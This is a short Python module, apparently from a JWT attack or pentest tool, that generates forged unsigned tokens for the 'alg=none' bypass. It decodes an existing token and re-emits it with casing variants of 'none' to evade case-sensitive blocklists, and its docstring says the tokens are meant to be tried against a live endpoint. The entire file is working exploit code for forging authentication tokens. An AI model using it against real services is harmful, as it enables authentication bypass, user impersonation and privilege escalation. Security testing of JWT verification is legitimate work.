"""
none_alg.py — the classic 'alg=none' bypass. Some JWT libraries, if the
verifying side doesn't explicitly pin which algorithms are acceptable,
will honor whatever "alg" the token's OWN header claims — including
"none", meaning no signature is required at all.

Tests several real-world variants seen in the wild, because some buggy
implementations only blocklist the exact string "none" case-sensitively.
"""

import base64
import json
from core.encoder import encode_unsigned

ALG_NONE_VARIANTS = ["none", "None", "NONE", "nOnE"]


def generate_candidates(original_token: str) -> list:
    """Returns a list of (description, forged_token) pairs to try against a live endpoint."""
    header_b64, payload_b64, _ = original_token.split(".")
    padding = "=" * (-len(payload_b64) % 4)
    payload = json.loads(base64.urlsafe_b64decode(payload_b64 + padding))
    padding = "=" * (-len(header_b64) % 4)
    original_header = json.loads(base64.urlsafe_b64decode(header_b64 + padding))

    candidates = []
    for variant in ALG_NONE_VARIANTS:
        header = dict(original_header, alg=variant)
        # Variant A: no signature segment content, but the trailing dot present
        forged = encode_unsigned(header, payload)
        candidates.append((f"alg={variant!r}, empty signature", forged))

    return candidates
